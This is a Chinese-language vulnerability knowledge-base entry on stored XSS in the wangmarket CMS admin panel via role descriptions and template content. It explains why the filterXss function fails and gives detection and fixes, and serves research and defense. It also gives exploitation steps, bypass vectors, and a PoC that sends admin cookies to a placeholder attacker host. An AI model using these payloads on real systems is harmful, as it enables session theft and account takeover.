---
id: web-generic-xss-wangmarket-role-description-template-stored
title: wangmarket 后台存储型 XSS：角色描述与模板内容未接 filterXss，多角色体系下后台 XSS 可窃取总管理/代理 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: wangmarket-role-description-template-stored-xss
tags:
- java
- wangmarket
- cms
- xss
- stored-xss
- admin
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1088
  verified_at: '2026-12-12T21:07:13+08:00'
  notes: 已对照原文与31图核对：filterXss 仅把 script/frame 字样替换为 xss_ 前缀（CASE_INSENSITIVE）且非全局；模板修改弹窗与角色描述新增（<script>alert('菜狗安全')</script> 保存后列表页弹窗）两处回显均有截图证明；多角色体系窃取总管理/代理 Cookie 与 CSRF 组合为原文论述。
url: /docs/web/generic/xss/web-generic-xss-wangmarket-role-description-template-stored/
draft: false
kb_aliases:
- wangmarket 存储型XSS
- 网市场 角色描述 XSS
- 模板修改 XSS
- filterXss 未覆盖回显点
---

## 一句话结论

wangmarket（网市场云建站系统）虽提供 `filterXss` 过滤（仅把 `script`/`frame` 字样替换为 `xss_script`/`xss_frame`，忽略大小写），但该函数并非全局生效：后台「模板修改/生成整站」与「角色管理-新增角色-角色描述」两处回显均未调用过滤，提交 `<script>alert(document.cookie)</script>` 保存后，后台页面渲染即执行；由于系统分总管理、代理、建站用户等多角色，后台存储型 XSS 可用于窃取更高权限（总管理/代理）的 Cookie。

## 原理

- **过滤函数本身很弱且非全局**：`filterXss(text)` 只做 `replaceAll` 把字符串里的 `script`、`frame`（`Pattern.CASE_INSENSITIVE`）替换成 `xss_script`/`xss_frame`，不清除事件属性、其它标签与编码变体；更关键的是它只是工具方法，需要每个输出点主动调用。
- **回显点 1：模板修改**：后台可编辑网站模板，插入 `<script>alert(...)</script>` 保存并"生成整站"后，后台页面渲染该模板数据时脚本执行（原文截图弹窗）。
- **回显点 2：角色描述**：权限管理 → 角色管理 → 添加角色，`角色描述` 字段保存 `<script>alert(...)</script>`，角色列表页加载时执行。
- **为什么有利用价值**：系统是多级角色架构（总管理、代理、下级代理、建站用户），后台 XSS 在管理员/代理浏览页面时触发，可读取其会话 Cookie/令牌并外带，横向接管更高权限账号；原文也指出可以与本系统的 CSRF 组合。
- **补充边界**：即便某输出点调用了 `filterXss`，其仅替换 `script`/`frame` 字样，`<img src=x onerror=...>`、`<svg onload=...>` 等仍可绕过（原文未实测该绕过，属按代码推断）。

## 触发条件

- 目标为 wangmarket（原文 v4.10），攻击者拥有可编辑模板或角色描述的后台权限（代理/管理员均有部分入口）。
- 受害者为更高权限角色（总管理/代理），会浏览被注入的模板或角色列表页面。
- 输出点未调用 `filterXss`，或调用了但可被非 script/frame 标签绕过。

## 利用步骤

1. 登录后台，进入模板编辑或角色管理，在可控文本域插入 XSS payload 并保存（模板需执行"生成整站"让数据落到页面）。
2. 用低权限账号先验证弹窗（原文用 `alert(菜狗安全)`）。
3. 把 payload 换成读取会话并外带的形式，如 `<script>new Image().src='http://attacker/?c='+encodeURIComponent(document.cookie)</script>`。
4. 等待高权限管理员/代理访问对应后台页面，从攻击者服务器日志收取 Cookie/令牌并复用会话。
5. 若目标点调用了 filterXss，改用 `<img src=x onerror=...>`、`<svg/onload=...>` 等不含 `script`/`frame` 字样的向量。

## PoC

```html
<!-- 角色描述 / 模板内容中提交 -->
<script>alert(document.domain)</script>
```

```html
<!-- 外带会话变体 -->
<script>new Image().src='http://attacker.example/?c='+encodeURIComponent(document.cookie)</script>
```

原文以 `alert` 弹窗验证两处回显；保存角色或生成整站后刷新后台页面即触发。

## 变体与关联

- 变体：`<img src=x onerror=alert(1)>`、`<svg onload=...>` 等不含 `script`/`frame` 字样的标签可绕过 `filterXss` 的字样替换逻辑（按代码推断，原文未实测）。
- 关联：同系统 CSRF 可组合使用，见 [[web-generic-csrf-wangmarket-agency-create-password-change]]；同系统 SQL 注入见 [[web-generic-sqli-wangmarket-datadictionary-tablename]]。
- 边界：后台 XSS 需要低权限后台入口与高权限用户浏览；若部署方加了 HttpOnly/SameSite 与 CSP，Cookie 窃取效果下降，可改为 CSRF 组合或读取页面令牌。

## 检测与防御

- 修复：所有输出点统一做 HTML 上下文编码（模板引擎自动转义），弃用基于字样替换的 `filterXss`；对富文本用白名单清洗（OWASP Java HTML Sanitizer）。
- 检测：角色描述、模板内容中出现 `<script`、`onerror=`、`onload=` 等特征；后台页面出现异常外连图片请求。
- 加固：会话 Cookie 加 HttpOnly/SameSite；后台加 CSP（`script-src 'self'` 并禁用内联）；最低权限分配后台角色。
